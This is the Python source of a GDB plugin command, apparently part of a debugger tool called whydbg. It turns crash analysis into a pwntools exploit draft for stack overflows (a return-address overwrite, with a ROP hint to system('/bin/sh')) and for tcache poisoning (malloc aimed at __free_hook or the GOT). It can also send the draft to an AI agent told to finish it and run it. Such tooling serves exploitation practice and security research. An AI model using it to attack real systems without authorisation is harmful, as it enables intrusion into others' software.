"""`why exploit`: a pwntools script draft from what whydbg already found.

The crash tells us most of what a first exploit needs: the offset to the
saved return address (from the cyclic pattern), the GOT and PLT, what
checksec allows, and, for a heap bug, the poisoned free list and the malloc
request that returns a chosen address. This writes a runnable `exploit.py`
skeleton with those facts filled in and the gaps marked `# TODO`.

It is a starting point, not a finished exploit: whydbg says so in the file.
"""

from __future__ import annotations

import os
import re
from typing import List, Optional

import gdb  # type: ignore

from whydbg import elf as elfmod
from whydbg import funcview as fv
from whydbg import gdb_plugin as gp


def _report() -> Optional[dict]:
    if gp.LAST_REPORT and gp.LAST_REPORT[0] == gp.STOP_ID:
        return gp.LAST_REPORT[1]
    from whydbg import integrations
    return integrations.instant_report()


def _input_channel() -> str:
    """How the program reads input: a redirected stdin file, or argv."""
    try:
        args = gdb.execute("show args", to_string=True)
    except gdb.error:
        args = ""
    m = re.search(r'"(.*)"', args)
    argline = m.group(1) if m else ""
    if "<" in argline:
        return "stdin"
    return "argv" if argline.strip() else "stdin"


def _header(data: dict) -> List[str]:
    cs = data.get("checksec") or {}
    allowed = []
    if not cs.get("nx", True):
        allowed.append("NX off: shellcode on the stack runs")
    if cs.get("pie"):
        allowed.append("PIE on: leak a code address before using one")
    else:
        allowed.append("no PIE: code addresses are fixed")
    if cs.get("canary"):
        allowed.append("canary on: a straight stack overflow is caught; leak it or jump a frame")
    if cs.get("relro") == "full":
        allowed.append("full RELRO: the GOT is read-only")
    elif cs.get("relro") in ("partial", "no"):
        allowed.append(f"{cs.get('relro')} RELRO: the GOT is writable")
    notes = "\n".join(f"#   - {a}" for a in allowed)
    return [
        "#!/usr/bin/env python3",
        "# Exploit draft written by whydbg (`why exploit`). A starting point, not a",
        "# finished exploit: the gaps are marked TODO. Verify every offset.",
        f"# Target: {data['binary']}  ·  verdict: {data.get('verdict_kind', '?')}",
        "# checksec says:",
        notes,
        "",
        "from pwn import *",
        "",
        f"context.binary = exe = ELF({data['binary']!r}, checksec=False)",
        "context.terminal = ['tmux', 'splitw', '-h']  # if you use tmux",
        "",
        "def start():",
        "    if args.REMOTE:",
        "        return remote(args.HOST or 'localhost', int(args.PORT or 0))",
        "    if args.GDB:",
        "        return gdb.debug([exe.path], gdbscript='c')",
        "    return process([exe.path])",
        "",
        "io = start()",
        "",
    ]


def _return_hijack(data: dict) -> List[str]:
    rh = data["return_hijack"]
    off = rh.get("offset")
    out = ["# --- stack buffer overflow: the saved return address is overwritten -------"]
    if off is None:
        out.append("# TODO: find the offset to the saved return address (cyclic(200), then")
        out.append("#       cyclic_find(<value in the return address>)).")
        off = "OFFSET  # TODO"
    else:
        out.append(f"# whydbg: the return address took bytes at offset {off} of a cyclic pattern.")
        out.append(f"offset = {off}")
        off = "offset"
    cs = data.get("checksec") or {}
    out.append("")
    if not cs.get("pie"):
        out += [
            "# No PIE: pick a target in the binary (one_gadget in libc needs a leak).",
            "# e.g. a win() function, or a ROP chain built from exe:",
            "# rop = ROP(exe); rop.call(exe.sym.system, [next(exe.search(b'/bin/sh'))])",
            "target = exe.sym.get('win') or 0xdeadbeef  # TODO: your target address",
            "",
            f"payload = flat({{ {off}: p64(target) }})",
        ]
    else:
        out += [
            "# PIE is on: a return address alone is not enough. Leak a code or libc",
            "# address first (e.g. print a saved return address), then:",
            "# target = leak - <known offset>",
            "target = 0xdeadbeef  # TODO: a resolved address, after a leak",
            "",
            f"payload = flat({{ {off}: p64(target) }})",
        ]
    out += _send("payload", data)
    out.append("io.interactive()")
    return out


def _tcache(data: dict) -> List[str]:
    poison = data["poison"]
    out = [
        "# --- tcache poisoning: a freed chunk's fd was overwritten -----------------",
        f"# whydbg: {poison['list']} will hand out an address of your choice.",
        f"# The winning request size is {poison['request']}.",
        "",
        "# The shape of the primitive (adapt the menu functions to this binary):",
        "def alloc(size, data):  pass  # TODO: the program's 'add' path",
        "def free(idx):          pass  # TODO: the program's 'delete' path",
        "def edit(idx, data):    pass  # TODO: the program's 'edit' path (the write after free)",
        "",
        "target = 0xdeadbeef  # TODO: where you want malloc to return (e.g. __free_hook, a GOT slot)",
        "",
    ]
    if data.get("safe_linking"):
        out += [
            "# glibc >= 2.32 (safe-linking): the stored fd is target ^ (chunk_addr >> 12).",
            "# Leak a heap address first, then:",
            "# def encrypt(pos, ptr): return ptr ^ (pos >> 12)",
            "",
        ]
    size = poison.get("size")
    req = (size - 16) if isinstance(size, int) else 24
    out += [
        f"a = alloc({req}, b'A')   # chunk that will be poisoned",
        f"b = alloc({req}, b'B')",
        "free(a)",
        "free(b)              # b, then a, are now in the bin",
        ("edit(b, encrypt(heap_b, target))  # overwrite b's fd (safe-linking)"
         if data.get("safe_linking") else
         "edit(b, p64(target))  # overwrite the freed chunk's fd"),
        "",
        f"alloc({req}, b'C')       # returns b",
        f"chosen = alloc({req}, b'whatever')  # returns `target`",
        "# now a write to `chosen` writes to `target`.",
        "",
        "io.interactive()",
    ]
    return out


def _send(var: str, data: dict) -> List[str]:
    if data.get("channel") == "argv":
        return [f"# the program read from argv; relaunch with the payload as an argument:",
                f"io = process([exe.path, {var}])  # TODO: adjust which argument",
                ""]
    return [f"io.sendline({var})", ""]


def _generic(data: dict) -> List[str]:
    out = ["# --- the crash --------------------------------------------------------------",
           f"# whydbg verdict: {data.get('verdict_text', '')}"]
    for line in data.get("facts", [])[:8]:
        out.append(f"#   - {line}")
    out += [
        "",
        "# No standard primitive was recognised automatically. Build from the facts",
        "# above: what bytes you control, and where they end up.",
        "payload = b'A' * 64  # TODO",
    ]
    out += _send("payload", data)
    out.append("io.interactive()")
    return out


def collect() -> dict:
    r = _report()
    if r is None:
        raise gdb.GdbError("why exploit: no crash to work from (run the program until it crashes)")
    v = r.get("verdict") or {}
    facts = r.get("exploit") or {}
    exe = gdb.current_progspace().filename
    data = {
        "binary": os.path.basename(exe) if exe else "./target",
        "verdict_kind": v.get("kind"), "verdict_text": v.get("text"),
        "checksec": facts.get("checksec"), "facts": facts.get("lines", []),
        "channel": _input_channel(), "return_hijack": None, "poison": None,
        "rating": facts.get("rating"), "glibc": facts.get("glibc"),
        "safe_linking": False,
    }
    rh = r.get("return_hijack")
    if rh:
        from whydbg import exploit as xp
        po = xp.pattern_offset(rh["value"])
        data["return_hijack"] = {"offset": po[1] if po else None}
    # a poisoned free list, from the exploit facts
    try:
        h = gp.current_heap()
        from whydbg import exploit as xp
        xp.set_fastbin_heads(gp.LAST_ARENA)
        for prim in xp.heap_primitives(gp._read, h, lambda a: ""):
            if prim["kind"] == "poisoned":
                m = re.search(r"\[0x([0-9a-f]+)\]", prim["list"])
                size = int(m.group(1), 16) if m else None
                data["poison"] = {"list": prim["list"], "size": size,
                                  "request": xp.tcache_request(size) if size else "the right size"}
                data["safe_linking"] = h.layout.safe_linking
                break
    except Exception:
        pass
    return data


def body(data: dict) -> List[str]:
    kind = data["verdict_kind"]
    if data["return_hijack"] and kind in ("control-flow-hijack", "stack-buffer-overflow"):
        return _return_hijack(data)
    if data["poison"]:
        return _tcache(data)
    return _generic(data)


def run(arg: str) -> None:
    words = arg.split()
    data = collect()
    lines = _header(data) + body(data)
    text = "\n".join(lines) + "\n"
    if "--json" in words:
        import json
        print(json.dumps(data, default=str))
        return
    path = next((w for w in words if not w.startswith("--")), "exploit.py")
    if os.path.exists(path) and "--force" not in words:
        raise gdb.GdbError(f"why exploit: {path} exists (use `why exploit {path} --force` to overwrite, "
                           f"or name another file)")
    with open(path, "w") as fh:
        fh.write(text)
    os.chmod(path, 0o755)
    strat = ("stack overflow → return address" if data["return_hijack"]
             else "tcache poisoning" if data["poison"] else "generic skeleton")
    print(f"whydbg: wrote {path} ({strat}). It is a draft: finish the TODOs.")
    print(f"{gp.DIM}   test it here:  python3 {path} GDB   ·  remote:  python3 {path} REMOTE HOST=… PORT=…{gp.RESET}")
    if "--c" in words:
        from whydbg import agent
        agent.ask(f"Finish this pwntools exploit draft for {data['binary']}. whydbg's verdict is "
                  f"\"{data.get('verdict_text','')}\". Fill the TODOs using GDB to check offsets and the "
                  f"binary's menu/input format, then run it to confirm. Draft:\n\n" + text, new=True, write=True)
